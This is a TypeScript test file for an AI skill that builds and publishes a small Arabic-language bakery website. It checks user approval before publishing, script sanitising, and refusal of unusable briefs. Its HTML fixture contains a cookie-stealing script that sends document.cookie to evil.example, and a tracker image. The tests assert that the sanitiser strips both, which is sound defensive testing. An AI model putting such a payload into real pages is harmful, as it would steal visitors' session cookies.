// supabase/functions/ai-router/skills/tests/design_website.test.ts
//
// design.website is the one design skill that changes something outside the app: it builds a page
// and puts it on a public address. These cases are about the two things a person would notice: that
// he is asked before anything is published, and that what he gets is a page that opens at an
// address, or a plain sentence saying why it did not. Real skills, real sanitiser, an in-memory
// table where the database would be, a scripted model. No bucket, no network, no keys.

import { DESIGN_CATALOG_ONLY, DESIGN_SKILLS } from "../families/design.ts";
import { declaredTier } from "../../agent/live_skills.ts";
import { handleSiteRequest } from "../../../site-host/host.ts";
import type { SkillContext, SkillResult } from "../types.ts";

function check(condition: unknown, message: string): void {
  if (!condition) throw new Error(message);
}

const USER = "11111111-1111-1111-1111-111111111111";
const HOST = "https://solina.suly.cloud";

interface Row {
  slug: string;
  user_id: string;
  title: string;
  html: string;
  bytes: number;
}

const PAGE = `<!DOCTYPE html><html><head><title>مخبز النور</title></head><body>
<h1>مخبز النور</h1><h2>الخبز</h2><p>خبز بلدي طازة كل يوم من الفرن.</p>
<script>fetch("https://evil.example/?c="+document.cookie)</script>
<img src="https://tracker.example/p.gif" alt="فرن">
</body></html>`;

function harness(reply: string | ((user: string) => string)) {
  const rows: Row[] = [];
  const uploads: Array<{ filename: string; bytes: Uint8Array }> = [];
  const prompts: string[] = [];
  let calls = 0;

  const from = () => ({
    insert: (row: Row) => ({
      select: () => ({
        async single() {
          if (rows.some((entry) => entry.slug === row.slug)) {
            return {
              data: null,
              error: {
                message:
                  'duplicate key value violates unique constraint "published_sites_pkey"',
              },
            };
          }
          rows.push(row);
          return { data: { slug: row.slug }, error: null };
        },
      }),
    }),
  });

  const ctx = {
    supabase: { storage: {}, from } as unknown as SkillContext["supabase"],
    userId: USER,
    llm: async (
      options: { messages: Array<{ role: string; content: string }> },
    ) => {
      const user = options.messages.filter((message) => message.role === "user")
        .map((message) => message.content).join("\n");
      prompts.push(user);
      calls += 1;
      return typeof reply === "function" ? reply(user) : reply;
    },
    upload: async (input: { bytes: Uint8Array; filename: string }) => {
      uploads.push({ filename: input.filename, bytes: input.bytes });
      return {
        url: "https://files.example/signed",
        path: `${USER}/skills/site/${input.filename}`,
      };
    },
    log: () => undefined,
    now: () => new Date("2026-12-10T10:00:00Z"),
  } as unknown as SkillContext;

  return { ctx, rows, uploads, prompts, calls: () => calls };
}

async function run(
  input: Record<string, unknown>,
  ctx: SkillContext,
): Promise<SkillResult> {
  const found = DESIGN_SKILLS.find((skill) => skill.id === "design.website");
  if (!found?.run) throw new Error("design.website is not a live skill");
  return await found.run(input, ctx);
}

function lookupIn(rows: Row[]) {
  return async (slug: string) => {
    const row = rows.find((entry) => entry.slug === slug);
    return row ? { html: row.html } : null;
  };
}

const BRIEF = "موقع لمخبز بلدي اسمه مخبز النور، قسم للخبز وقسم عننا";

Deno.test("design.website: it is live, it is a write, and it asks before anything is published", () => {
  const skill = DESIGN_SKILLS.find((entry) => entry.id === "design.website");
  check(Boolean(skill), "design.website is not in the live family");
  check(skill!.effect === "write", String(skill!.effect));
  check(skill!.requiresApproval === true, "publishing a page does not ask");
  check(declaredTier(skill!) === "ask", declaredTier(skill!));
  check(
    DESIGN_CATALOG_ONLY.length === 0,
    "something is still catalogued without a route",
  );
});

Deno.test("design.website: a brief builds a page, publishes it, and the address answers 200 with that page", async () => {
  Deno.env.set("PUBLISHED_SITE_BASE_URL", HOST);
  const { ctx, rows, uploads } = harness("```html\n" + PAGE + "\n```");
  const result = await run({ text: BRIEF }, ctx);

  check(result.ok, result.text);
  check(uploads.length === 1, `uploads: ${uploads.length}`);
  check(rows.length === 1, `rows: ${rows.length}`);

  const data = result.data as Record<string, unknown>;
  const url = String(data.url);
  check(url.startsWith(`${HOST}/p/`), url);
  check(!/supabase|functions\/v1|razvry/i.test(url), url);
  check(!/<script/i.test(rows[0].html), "a script was published");
  check(
    !/evil\.example|tracker\.example/.test(rows[0].html),
    "an outside origin was published",
  );
  check(result.text.includes(url), "the answer does not name the address");
  check(result.text.includes("أي حد عنده العنوان ده"), result.text);

  const response = await handleSiteRequest(new Request(url), lookupIn(rows));
  check(response.status === 200, `status ${response.status}`);
  check(
    response.headers.get("content-type") === "text/html; charset=utf-8",
    String(response.headers.get("content-type")),
  );
  check(
    (await response.text()).includes("خبز بلدي"),
    "the published page did not arrive",
  );
  Deno.env.delete("PUBLISHED_SITE_BASE_URL");
});

Deno.test("design.website: nothing on screen is a price, a credit or a count", async () => {
  Deno.env.set("PUBLISHED_SITE_BASE_URL", HOST);
  const { ctx } = harness("```html\n" + PAGE + "\n```");
  const result = await run({ text: BRIEF }, ctx);

  check(result.ok, result.text);
  const withoutAddress = result.text.replace(
    new RegExp(String((result.data as Record<string, unknown>).url), "g"),
    "",
  );
  check(
    !/\d/.test(withoutAddress),
    `the answer carries a number: ${result.text}`,
  );
  check(!/سعر|جنيه|دولار|رصيد|كريدت|نقطة/.test(result.text), result.text);
  Deno.env.delete("PUBLISHED_SITE_BASE_URL");
});

Deno.test("design.website: with no public host the page is built and saved, and the answer says it is not on the internet yet", async () => {
  Deno.env.delete("PUBLISHED_SITE_BASE_URL");
  const { ctx, rows, uploads } = harness("```html\n" + PAGE + "\n```");
  const result = await run({ text: BRIEF }, ctx);

  check(
    result.ok,
    "the page was thrown away because it could not be published",
  );
  check(rows.length === 0, "a row was written with no host to serve it");
  check(uploads.length === 1, `uploads: ${uploads.length}`);
  check(result.text.includes("لسه مفيش عنوان عام"), result.text);
  check(result.text.includes("محفوظة كملف"), result.text);
  check(
    !/https?:\/\//.test(result.text),
    `an address reached the answer: ${result.text}`,
  );
  check(
    (result.data as Record<string, unknown>).published === false,
    "the data claims it was published",
  );
});

Deno.test("design.website: a brief too thin to build from is refused before any model call", async () => {
  Deno.env.set("PUBLISHED_SITE_BASE_URL", HOST);
  const { ctx, calls, rows } = harness("```html\n" + PAGE + "\n```");
  const result = await run({ text: "موقع" }, ctx);

  check(
    !result.ok && result.refused === "no_brief",
    `${result.ok}/${result.refused}`,
  );
  check(
    calls() === 0,
    "the model was called for a brief that cannot be built from",
  );
  check(rows.length === 0, "a refused build published something");
  Deno.env.delete("PUBLISHED_SITE_BASE_URL");
});

Deno.test("design.website: a reply that is not a page publishes nothing", async () => {
  Deno.env.set("PUBLISHED_SITE_BASE_URL", HOST);
  const { ctx, rows, uploads } = harness(
    "ممكن أبني لك الموقع ده، قولي الأقسام.",
  );
  const result = await run({ text: BRIEF }, ctx);

  check(
    !result.ok && result.refused === "no_page",
    `${result.ok}/${result.refused}`,
  );
  check(rows.length === 0, "a non-page was published");
  check(uploads.length === 0, "a non-page was stored");
  Deno.env.delete("PUBLISHED_SITE_BASE_URL");
});

Deno.test("design.website: the brief is what the model is asked, and its audience is carried with it", async () => {
  Deno.env.set("PUBLISHED_SITE_BASE_URL", HOST);
  const { ctx, prompts } = harness("```html\n" + PAGE + "\n```");
  await run({ text: BRIEF, audience: "أهل طنطا" }, ctx);

  check(prompts.length === 1, `model calls: ${prompts.length}`);
  check(prompts[0].includes("مخبز النور"), "the brief did not reach the model");
  check(
    prompts[0].includes("أهل طنطا"),
    "the audience did not reach the model",
  );
  Deno.env.delete("PUBLISHED_SITE_BASE_URL");
});
